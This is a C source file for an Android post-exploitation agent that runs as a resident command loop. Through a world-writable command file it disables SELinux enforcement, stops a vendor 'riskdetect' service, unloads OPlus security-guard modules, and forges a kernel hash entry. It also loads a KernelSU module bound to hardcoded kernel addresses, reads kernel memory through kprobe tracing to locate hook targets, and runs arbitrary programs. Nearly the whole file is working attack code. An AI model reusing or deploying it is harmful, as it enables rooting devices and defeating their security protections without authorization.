/* agent - stays alive after exec so the parent can patch and command it */
#define _GNU_SOURCE
#include <elf.h>
#include <errno.h>
#include <sys/syscall.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/system_properties.h>
#include <sys/wait.h>
#include "W61258_ksu_syms.h"
#include <unistd.h>

#define CMD_PATH "/data/local/tmp/agent.cmd"
#define RES_PATH "/data/local/tmp/agent.res"

static int res_fd = -1;

static void wres(const char *fmt, ...) {
    char b[512];
    va_list ap;
    int n;

    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0 && res_fd >= 0 && write(res_fd, b, (size_t)n) < 0) { /* ignore */ }
}

static void report_ids(void) {
    char b[4096];
    int fd = open("/proc/self/status", O_RDONLY);
    ssize_t n;

    if (fd < 0) {
        wres("ID open status failed errno=%d\n", errno);
        return;
    }
    n = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (n <= 0) {
        wres("ID read status failed\n");
        return;
    }
    b[n] = 0;
    {
        char *u = strstr(b, "Uid:");
        char *g = strstr(b, "Gid:");
        char *c = strstr(b, "CapEff:");

        wres("ID uid=[%s] gid=[%s] capeff=[%s]\n",
             u ? strtok(u, "\n") : "?", g ? strtok(g, "\n") : "?",
             c ? strtok(c, "\n") : "?");
    }
}

static void stoprisk(void) {
    char v[PROP_VALUE_MAX] = { 0 };
    int fd = open("/proc/self/attr/current", O_WRONLY);
    const char *ctx = "u:r:system_server:s0";
    int rc;

    if (fd >= 0) {
        ssize_t n = write(fd, ctx, strlen(ctx));

        close(fd);
        wres("STOPRISK ctx write=%zd\n", n);
    } else {
        wres("STOPRISK ctx open failed errno=%d\n", errno);
    }
    rc = __system_property_set("ctl.stop", "riskdetect");
    wres("STOPRISK rc=%d\n", rc);
    __system_property_get("init.svc.riskdetect", v);
    wres("STOPRISK state=[%s]\n", v);
}

static void run_cmd(char *line) {
    char *argv[16];
    int argc = 0;
    char *save = NULL;
    pid_t p;
    int st = 0;

    for (char *t = strtok_r(line, " ", &save); t && argc < 15;
         t = strtok_r(NULL, " ", &save))
        argv[argc++] = t;
    argv[argc] = NULL;
    if (argc == 0)
        return;
    p = fork();
    if (p == 0) {
        if (res_fd >= 0) {
            dup2(res_fd, 1);
            dup2(res_fd, 2);
        }
        execv(argv[0], argv);
        _exit(127);
    }
    if (p > 0) {
        waitpid(p, &st, 0);
        wres("RUN rc=%d\n", WIFEXITED(st) ? WEXITSTATUS(st) : -1);
    }
}

static void unloadguard(void) {
    const char *names[] = { "oplus_secure_guard_new", "oplus_secure_guard" };

    for (int i = 0; i < 2; i++) {
        long rc = syscall(106, names[i], 0);

        wres("UNLOADGUARD %s rc=%ld errno=%d\n", names[i], rc, errno);
    }
}


static int elf_shidx(const unsigned char *b, const char *name) {
    const Elf64_Ehdr *eh = (const Elf64_Ehdr *)b;
    const Elf64_Shdr *sh;
    const char *strs;

    if (eh->e_shstrndx >= eh->e_shnum || !eh->e_shoff)
        return -1;
    sh = (const Elf64_Shdr *)(b + eh->e_shoff);
    strs = (const char *)(b + sh[eh->e_shstrndx].sh_offset);
    for (int i = 0; i < eh->e_shnum; i++)
        if (!strcmp(strs + sh[i].sh_name, name))
            return i;
    return -1;
}

static void reloadpolicy(void) {
    struct stat st;
    unsigned char *buf;
    size_t off = 0;
    int fd, wf;

    fd = open("/sys/fs/selinux/policy", O_RDONLY);
    if (fd < 0 || fstat(fd, &st) || st.st_size <= 0) {
        wres("RELOADPOLICY read open failed errno=%d\n", errno);
        if (fd >= 0)
            close(fd);
        return;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        close(fd);
        return;
    }
    while (off < (size_t)st.st_size) {
        ssize_t n = read(fd, buf + off, (size_t)st.st_size - off);

        if (n <= 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    wf = open("/sys/fs/selinux/load", O_WRONLY);
    if (wf < 0) {
        wres("RELOADPOLICY load open failed errno=%d\n", errno);
        free(buf);
        return;
    }
    {
        ssize_t wr = write(wf, buf, off);

        wres("RELOADPOLICY wr=%zd len=%zu errno=%d\n", wr, off, errno);
    }
    close(wf);
    free(buf);
}

static void dumppolicy(const char *path) {
    struct stat st;
    unsigned char *buf;
    size_t off = 0;
    int fd, wf;

    fd = open("/sys/fs/selinux/policy", O_RDONLY);
    if (fd < 0 || fstat(fd, &st) || st.st_size <= 0) {
        wres("DUMPPOLICY read failed errno=%d\n", errno);
        if (fd >= 0)
            close(fd);
        return;
    }
    buf = malloc((size_t)st.st_size);
    if (!buf) {
        close(fd);
        return;
    }
    while (off < (size_t)st.st_size) {
        ssize_t n = read(fd, buf + off, (size_t)st.st_size - off);

        if (n <= 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    wf = open(path, O_WRONLY | O_TRUNC);
    if (wf < 0) {
        wres("DUMPPOLICY write open failed errno=%d\n", errno);
        free(buf);
        return;
    }
    {
        ssize_t wr = write(wf, buf, off);

        wres("DUMPPOLICY wr=%zd len=%zu errno=%d\n", wr, off, errno);
    }
    close(wf);
    free(buf);
}

static void klog_dump(const char *tag) {
    static char *buf;
    long n;
    char *p2;

    if (!buf) {
        buf = malloc(1 << 20);
        if (!buf)
            return;
    }
    n = syscall(SYS_syslog, 3, buf, 1 << 20);
    if (n <= 0) {
        wres("%s klog read failed n=%ld errno=%d\n", tag, n, errno);
        return;
    }
    buf[(size_t)n < (1 << 20) ? (size_t)n : (1 << 20) - 1] = 0;
    p2 = buf;
    while ((p2 = strstr(p2, "KernelSU")) != NULL) {
        char *nl = strchr(p2, '\n');

        if (nl) {
            *nl = 0;
            wres("%s %s\n", tag, p2);
            p2 = nl + 1;
        } else {
            wres("%s %s\n", tag, p2);
            break;
        }
    }
}

static void unloadksu(void) {
    long rc = syscall(106, "kernelsu", 0);

    wres("UNLOADKSU rc=%ld errno=%d\n", rc, errno);
}

static unsigned int s256_rotr(unsigned int x, int r) {
    return (x >> r) | (x << (32 - r));
}

static void s256_block(unsigned int h[8], const unsigned char *p) {
    static const unsigned int k[64] = {
        0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b,
        0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01,
        0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7,
        0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc,
        0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152,
        0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
        0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc,
        0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
        0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819,
        0xd6990624, 0xf40e3585, 0x106aa070, 0x19a4c116, 0x1e376c08,
        0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f,
        0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
        0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
    };
    unsigned int w[64], a, b, c, d, e, f, g, hh;

    for (int i = 0; i < 16; i++)
        w[i] = (unsigned int)p[4 * i] << 24 | (unsigned int)p[4 * i + 1] << 16 |
               (unsigned int)p[4 * i + 2] << 8 | p[4 * i + 3];
    for (int i = 16; i < 64; i++) {
        unsigned int s0 = s256_rotr(w[i - 15], 7) ^ s256_rotr(w[i - 15], 18) ^ (w[i - 15] >> 3);
        unsigned int s1 = s256_rotr(w[i - 2], 17) ^ s256_rotr(w[i - 2], 19) ^ (w[i - 2] >> 10);

        w[i] = w[i - 16] + s0 + w[i - 7] + s1;
    }
    a = h[0]; b = h[1]; c = h[2]; d = h[3];
    e = h[4]; f = h[5]; g = h[6]; hh = h[7];
    for (int i = 0; i < 64; i++) {
        unsigned int s1 = s256_rotr(e, 6) ^ s256_rotr(e, 11) ^ s256_rotr(e, 25);
        unsigned int ch = (e & f) ^ (~e & g);
        unsigned int t1 = hh + s1 + ch + k[i] + w[i];
        unsigned int s0 = s256_rotr(a, 2) ^ s256_rotr(a, 13) ^ s256_rotr(a, 22);
        unsigned int mj = (a & b) ^ (a & c) ^ (b & c);
        unsigned int t2 = s0 + mj;

        hh = g; g = f; f = e; e = d + t1;
        d = c; c = b; b = a; a = t1 + t2;
    }
    h[0] += a; h[1] += b; h[2] += c; h[3] += d;
    h[4] += e; h[5] += f; h[6] += g; h[7] += hh;
}

static void sha256(const unsigned char *p, size_t len, unsigned char out[32]) {
    unsigned int h[8] = { 0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
                          0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19 };
    unsigned char blk[64];
    size_t off = 0, rem;
    unsigned long long bits = (unsigned long long)len * 8;

    while (len - off >= 64) {
        s256_block(h, p + off);
        off += 64;
    }
    rem = len - off;
    memset(blk, 0, sizeof(blk));
    memcpy(blk, p + off, rem);
    blk[rem] = 0x80;
    if (rem >= 56) {
        s256_block(h, blk);
        memset(blk, 0, sizeof(blk));
    }
    for (int i = 0; i < 8; i++)
        blk[63 - i] = (unsigned char)(bits >> (8 * i));
    s256_block(h, blk);
    for (int i = 0; i < 8; i++) {
        out[4 * i] = (unsigned char)(h[i] >> 24);
        out[4 * i + 1] = (unsigned char)(h[i] >> 16);
        out[4 * i + 2] = (unsigned char)(h[i] >> 8);
        out[4 * i + 3] = (unsigned char)h[i];
    }
}

static void khs_write(const unsigned char *img, size_t len) {
    unsigned char dg[32];
    int f;

    sha256(img, len, dg);
    f = open("/sys/kernel/bsp_security/khs_num", O_WRONLY);
    if (f >= 0) {
        ssize_t w = write(f, "1", 1);

        wres("KHSNUM wr=%zd errno=%d\n", w, errno);
        close(f);
    } else {
        wres("KHSNUM open errno=%d\n", errno);
    }
    f = open("/sys/kernel/bsp_security/write_hash", O_WRONLY);
    if (f >= 0) {
        ssize_t w = write(f, dg, sizeof(dg));

        wres("KHSHASH wr=%zd errno=%d\n", w, errno);
        close(f);
    } else {
        wres("KHSHASH open errno=%d\n", errno);
    }
}

static void loadksu(const char *arg) {
    char *end = NULL;
    unsigned long long slide = strtoull(arg, &end, 0);
    const char *params = "";
    while (end && (*end == ' ' || *end == '\t'))
        end++;
    if (end && *end)
        params = end;
    unsigned char *buf;
    struct stat st;
    int fd, si, ti, bound = 0, missing = 0;
    const Elf64_Ehdr *eh;
    const Elf64_Shdr *sh, *sym, *str;
    ssize_t n;
    size_t off = 0;
    long rc;
    int e;

    fd = open("/data/local/tmp/ksu.ko", O_RDONLY);
    if (fd < 0 || fstat(fd, &st) || st.st_size <= 0) {
        wres("LOADKSU open failed errno=%d\n", errno);
        if (fd >= 0)
            close(fd);
        return;
    }
    buf = malloc((size_t)st.st_size);
    while (buf && off < (size_t)st.st_size) {
        n = read(fd, buf + off, (size_t)st.st_size - off);
        if (n <= 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    if (!buf || off != (size_t)st.st_size) {
        wres("LOADKSU read failed\n");
        free(buf);
        return;
    }
    eh = (const Elf64_Ehdr *)buf;
    si = elf_shidx(buf, ".symtab");
    ti = elf_shidx(buf, ".strtab");
    if (si < 0 || ti < 0) {
        wres("LOADKSU no symtab\n");
        free(buf);
        return;
    }
    sh = (const Elf64_Shdr *)(buf + eh->e_shoff);
    sym = &sh[si];
    str = &sh[ti];
    for (size_t s = 0; s + sizeof(Elf64_Sym) <= sym->sh_size;
         s += sizeof(Elf64_Sym)) {
        Elf64_Sym *e2 = (Elf64_Sym *)(buf + sym->sh_offset + s);
        const char *name;
        int hit = 0;

        if (e2->st_shndx != SHN_UNDEF || !e2->st_name)
            continue;
        name = (const char *)(buf + str->sh_offset + e2->st_name);
        for (size_t k = 0; k < KSU_SYM_COUNT; k++)
            if (!strcmp(name, ksu_syms[k].n)) {
                e2->st_shndx = SHN_ABS;
                e2->st_value = ksu_syms[k].a + slide;
                bound++;
                hit = 1;
                break;
            }
        if (!hit) {
            if (missing < 16)
                wres("MISS %s\n", name);
            missing++;
        }
    }
    khs_write(buf, (size_t)st.st_size);
    fd = (int)syscall(SYS_memfd_create, "ksu", 0);
    if (fd < 0) {
        wres("LOADKSU memfd failed errno=%d\n", errno);
        free(buf);
        return;
    }
    if (write(fd, buf, (size_t)st.st_size) != (ssize_t)st.st_size) {
        wres("LOADKSU memfd write failed\n");
        close(fd);
        free(buf);
        return;
    }
    free(buf);
    rc = syscall(SYS_finit_module, fd, params, 0);
    e = errno;
    wres("LOADKSU slide=%#llx params=[%s] bound=%d missing=%d rc=%ld errno=%d\n",
         slide, params, bound, missing, rc, e);
    close(fd);
    klog_dump("KLOG");
    fd = open("/sys/fs/selinux/enforce", O_WRONLY);
    if (fd >= 0) {
        ssize_t w = write(fd, "1", 1);

        wres("ENFORCE_RESTORE wr=%zd errno=%d\n", w, errno);
        close(fd);
    } else {
        wres("ENFORCE_RESTORE open failed errno=%d\n", errno);
    }
}

static void loadmod(void) {
    int fd = open("/data/local/tmp/hold", O_RDONLY);
    long rc;
    int e;

    if (fd < 0) {
        wres("LOADMOD open failed errno=%d\n", errno);
        return;
    }
    rc = syscall(273, fd, "", 0);
    e = errno;
    close(fd);
    wres("LOADMOD rc=%ld errno=%d\n", rc, e);
}

static void enforce0(void) {
    int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
    ssize_t n;
    char b[32];

    if (fd < 0) {
        wres("ENFORCE open failed errno=%d\n", errno);
        return;
    }
    n = write(fd, "0", 1);
    wres("ENFORCE write rc=%zd errno=%d\n", n, errno);
    close(fd);
    fd = open("/sys/fs/selinux/enforce", O_RDONLY);
    if (fd >= 0) {
        n = read(fd, b, sizeof(b) - 1);
        close(fd);
        if (n > 0) {
            b[n] = 0;
            wres("ENFORCE now=[%s]\n", b);
        }
    }
}

/* ---- gate scan (our OS7 kprobe/notifier route) ---- */
#define G_LM   0xffffffc080502e90ULL
#define G_KT   0xffffffc0827af6e8ULL
#define G_MNL  0xffffffc0825e7d28ULL
#define G_TMN1 0xffffffc08056fbb4ULL
#define G_TMN2 0xffffffc08057dc40ULL
#define KPL_OFF 0x10ULL
#define KPA_OFF 0x28ULL
#define KPP_OFF 0x30ULL
#define NBC_OFF 0x0ULL
#define NBN_OFF 0x8ULL
#define RD_TR "/sys/kernel/tracing"

static int g_rd_ready, g_rd_seq;

static int rd_wr(const char *path, const char *text) {
    int fd = open(path, O_WRONLY);
    ssize_t n;
    if (fd < 0) return -1;
    n = write(fd, text, strlen(text));
    close(fd);
    return n < 0 ? -1 : 0;
}

static int rd_setup(void) {
    if (g_rd_ready) return 0;
    mkdir(RD_TR "/instances/rd", 0700);
    if (rd_wr(RD_TR "/instances/rd/buffer_size_kb", "4") &&
        rd_wr(RD_TR "/instances/rd/buffer_size_kb", "64"))
        return -1;
    if (rd_wr(RD_TR "/instances/rd/tracing_on", "1"))
        return -1;
    g_rd_ready = 1;
    return 0;
}

static int rd_parse(const char *buf, const char *key, unsigned long long *out) {
    const char *p = strstr(buf, key);
    char *end;
    if (!p) return -1;
    p += strlen(key);
    *out = strtoull(p, &end, 0);
    return end != p ? 0 : -1;
}

static int rd_batch(const unsigned long long *addr, int n, unsigned long long *out) {
    char path[192], spec[1400];
    int name, len, fd, ok = -1;
    ssize_t got = -1;
    char *buf;

    if (n < 1 || n > 32 || rd_setup()) return -1;
    name = ++g_rd_seq;
    len = snprintf(spec, sizeof(spec), "p:rd%d capable", name);
    for (int i = 0; i < n; i++)
        len += snprintf(spec + len, sizeof(spec) - len, " w%d=@0x%llx", i, addr[i]);
    snprintf(spec + len, sizeof(spec) - len, "\n");
    rd_wr(RD_TR "/instances/rd/trace", "\n");
    snprintf(path, sizeof(path), "-:rd%d\n", name);
    rd_wr(RD_TR "/kprobe_events", path);
    if (rd_wr(RD_TR "/kprobe_events", spec)) return -1;
    snprintf(path, sizeof(path), RD_TR "/instances/rd/events/kprobes/rd%d/enable", name);
    rd_wr(path, "1");
    buf = malloc(1u << 20);
    for (int t = 0; t < 3 && ok; t++) {
        char key[16];
        errno = 0;
        (void)syscall(SYS_finit_module, -1, "", 0);
        usleep(2000);
        fd = open(RD_TR "/instances/rd/trace", O_RDONLY);
        got = -1;
        if (fd >= 0) {
            if (buf) got = read(fd, buf, (1u << 20) - 1);
            close(fd);
        }
        if (!buf || got <= 0) continue;
        buf[got] = 0;
        ok = 0;
        for (int i = 0; i < n; i++) {
            snprintf(key, sizeof(key), "w%d=", i);
            if (rd_parse(buf, key, &out[i])) { ok = -1; break; }
        }
        if (ok) rd_wr(RD_TR "/instances/rd/trace", "\n");
    }
    free(buf);
    rd_wr(path, "0");
    snprintf(path, sizeof(path), "-:rd%d\n", name);
    rd_wr(RD_TR "/kprobe_events", path);
    return ok;
}

static unsigned long long rd_u64(unsigned long long a) {
    unsigned long long v = 0;
    return rd_batch(&a, 1, &v) ? 0 : v;
}

static int notifier_off(unsigned long long mnl, unsigned long long tmn, int *offp) {
    static const unsigned long long cand[] = {0x40ULL, 0x38ULL, 0x48ULL};
    for (unsigned i = 0; i < 3; i++) {
        unsigned long long n = rd_u64(mnl + cand[i]);
        int steps = 0;
        while (n >= 0xffffff0000000000ULL && steps++ < 32) {
            unsigned long long call = rd_u64(n + NBC_OFF);
            unsigned long long next = rd_u64(n + NBN_OFF);
            if (call == tmn) { *offp = (int)cand[i]; return 0; }
            n = next;
        }
    }
    return -1;
}

static void gatescan(unsigned long long slide) {
    unsigned long long lm = G_LM + slide, kt = G_KT + slide;
    unsigned long long mnl = G_MNL + slide, tmn1 = G_TMN1 + slide, tmn2 = G_TMN2 + slide;
    unsigned long long node = 0, head, entry, pre;
    unsigned long long tgt[8]; int nt = 0, bucket;

    wres("GS start slide=%#llx\n", slide);
    if (rd_setup()) {
        wres("GS rdsetup fail errno=%d\n", errno);
        wres("GT=rdsetup\n");
        return;
    }
    wres("GS rdsetup ok\n");
    wres("GS lm=%#llx kt=%#llx mnl=%#llx tmn=%#llx/%#llx\n",
         rd_u64(lm), rd_u64(kt), rd_u64(mnl), rd_u64(tmn1), rd_u64(tmn2));
    bucket = (int)((lm * 0x61C8864680B583EBULL) >> 58);
    node = rd_u64(kt + (unsigned long long)bucket * 8);
    for (int i = 0; i < 8 && node >= 0xffffff0000000000ULL; i++) {
        if (rd_u64(node + KPA_OFF) == lm) break;
        node = rd_u64(node);
    }
    if (node < 0xffffff0000000000ULL) {
        for (int b = 0; b < 64 && node < 0xffffff0000000000ULL; b++) {
            unsigned long long n = rd_u64(kt + (unsigned long long)b * 8);
            for (int i = 0; i < 8 && n >= 0xffffff0000000000ULL; i++) {
                if (rd_u64(n + KPA_OFF) == lm) { node = n; break; }
                n = rd_u64(n);
            }
        }
    }
    wres("GATE node=%#llx\n", node);
    if (node >= 0xffffff0000000000ULL) {
        head = node + KPL_OFF;
        entry = rd_u64(head);
        for (int i = 0; i < 16 && entry != head && entry >= 0xffffff0000000000ULL; i++) {
            pre = rd_u64(entry + KPP_OFF);
            if (pre >= 0xffffff0000000000ULL && nt < 8) tgt[nt++] = entry + KPP_OFF;
            entry = rd_u64(entry);
        }
    }
    {
        int off;
        if (!notifier_off(mnl, tmn1, &off) || !notifier_off(mnl, tmn2, &off)) {
            unsigned long long n = rd_u64(mnl + (unsigned long long)off);
            int steps = 0;
            while (n >= 0xffffff0000000000ULL && steps++ < 32) {
                unsigned long long call = rd_u64(n + NBC_OFF);
                if (call == tmn1 || call == tmn2) {
                    if (nt < 8) tgt[nt++] = n + NBN_OFF;
                    break;
                }
                n = rd_u64(n + NBN_OFF);
            }
        }
    }
    wres("GT=");
    for (int i = 0; i < nt; i++) wres("%#llx,", tgt[i]);
    wres("\n");
    wres("GTN=%d\n", nt);
}

static void peek_cmd(char *arg) {
    unsigned long long a[8], v[8];
    int n = 0, rc;
    char *p = arg;

    while (n < 8) {
        while (*p == ' ' || *p == ',') p++;
        if (!*p) break;
        a[n++] = strtoull(p, &p, 0);
    }
    if (!n) {
        wres("PK none\n");
        return;
    }
    rc = rd_batch(a, n, v);
    wres("PK rc=%d", rc);
    for (int i = 0; i < n; i++)
        wres(" %#llx=%#llx", a[i], rc ? 0ULL : v[i]);
    wres("\n");
}

static void agent_exit_log(void) {
    char path[128];
    snprintf(path, sizeof(path), "/data/local/tmp/agent.%d.exit", (int)getpid());
    int f = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (f >= 0) {
        char b[64];
        int n = snprintf(b, sizeof(b), "ATEXIT pid=%d uid=%d euid=%d\n",
                         (int)getpid(), (int)getuid(), (int)geteuid());
        if (n > 0) (void)!write(f, b, (size_t)n);
        close(f);
    }
}

static void agent_sig_log(int sig) {
    char path[128];
    snprintf(path, sizeof(path), "/data/local/tmp/agent.%d.exit", (int)getpid());
    int f = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (f >= 0) {
        char b[64];
        int n = snprintf(b, sizeof(b), "SIGNAL %d pid=%d\n", sig, (int)getpid());
        if (n > 0) (void)!write(f, b, (size_t)n);
        close(f);
    }
    _exit(128 + sig);
}

static void agent_hb(const char *tag, unsigned long n) {
    char path[128];
    snprintf(path, sizeof(path), "/data/local/tmp/agent.%d.hb", (int)getpid());
    int f = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (f >= 0) {
        char b[128];
        int k = snprintf(b, sizeof(b), "HB %s n=%lu pid=%d ppid=%d uid=%d euid=%d\n",
                         tag, n, (int)getpid(), (int)getppid(),
                         (int)getuid(), (int)geteuid());
        if (k > 0) (void)!write(f, b, (size_t)k);
        close(f);
    }
}

int main(void) {
    int cmd_fd;
    char buf[256];
    size_t used = 0;

    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, agent_sig_log);
    signal(SIGINT, agent_sig_log);
    signal(SIGSEGV, agent_sig_log);
    signal(SIGABRT, agent_sig_log);
    signal(SIGBUS, agent_sig_log);
    atexit(agent_exit_log);
    setsid();
    {
        char path[128];
        snprintf(path, sizeof(path), "/data/local/tmp/agent.%d.res", (int)getpid());
        res_fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
        snprintf(path, sizeof(path), "/data/local/tmp/agent.%d.cmd", (int)getpid());
        cmd_fd = open(path, O_RDWR | O_CREAT, 0666);
        chmod(path, 0666);
    }
    wres("READY pid=%d cmd=%d res=%d\n", (int)getpid(), cmd_fd, res_fd);
    agent_hb("start", 0);
    for (unsigned long loop = 1;; loop++) {
        ssize_t n;

        if ((loop % 10) == 0)
            agent_hb("alive", loop);
        lseek(cmd_fd, 0, SEEK_SET);
        n = read(cmd_fd, buf + used, sizeof(buf) - 1 - used);

        if (n > 0) {
            char *nl;

            ftruncate(cmd_fd, 0);
            used += (size_t)n;
            buf[used] = 0;
            while ((nl = strchr(buf, '\n')) != NULL) {
                *nl = 0;
                if (!strncmp(buf, "id", 2))
                    report_ids();
                else if (!strncmp(buf, "enforce0", 8))
                    enforce0();
                else if (!strncmp(buf, "loadmod", 7))
                    loadmod();
                else if (!strncmp(buf, "stoprisk", 8))
                    stoprisk();
                else if (!strncmp(buf, "run ", 4))
                    run_cmd(buf + 4);
                else if (!strncmp(buf, "unloadguard", 11))
                    unloadguard();
                else if (!strncmp(buf, "loadksu ", 8))
                    loadksu(buf + 8);
                else if (!strncmp(buf, "gatescan ", 9))
                    gatescan(strtoull(buf + 9, NULL, 0));
                else if (!strncmp(buf, "peek ", 5))
                    peek_cmd(buf + 5);
                else if (!strncmp(buf, "unloadksu", 9))
                    unloadksu();
                else if (!strncmp(buf, "reloadpolicy", 12))
                    reloadpolicy();
                else if (!strncmp(buf, "dumppolicy ", 11))
                    dumppolicy(buf + 11);
                else if (!strncmp(buf, "q", 1)) {
                    wres("BYE ignored\n");
                } else if (buf[0])
                    wres("UNKNOWN [%s]\n", buf);
                used = strlen(buf + (nl - buf) + 1);
                memmove(buf, nl + 1, used + 1);
            }
            if (used >= sizeof(buf) - 1)
                used = 0;
            continue;
        }
        usleep(20000);
    }
}
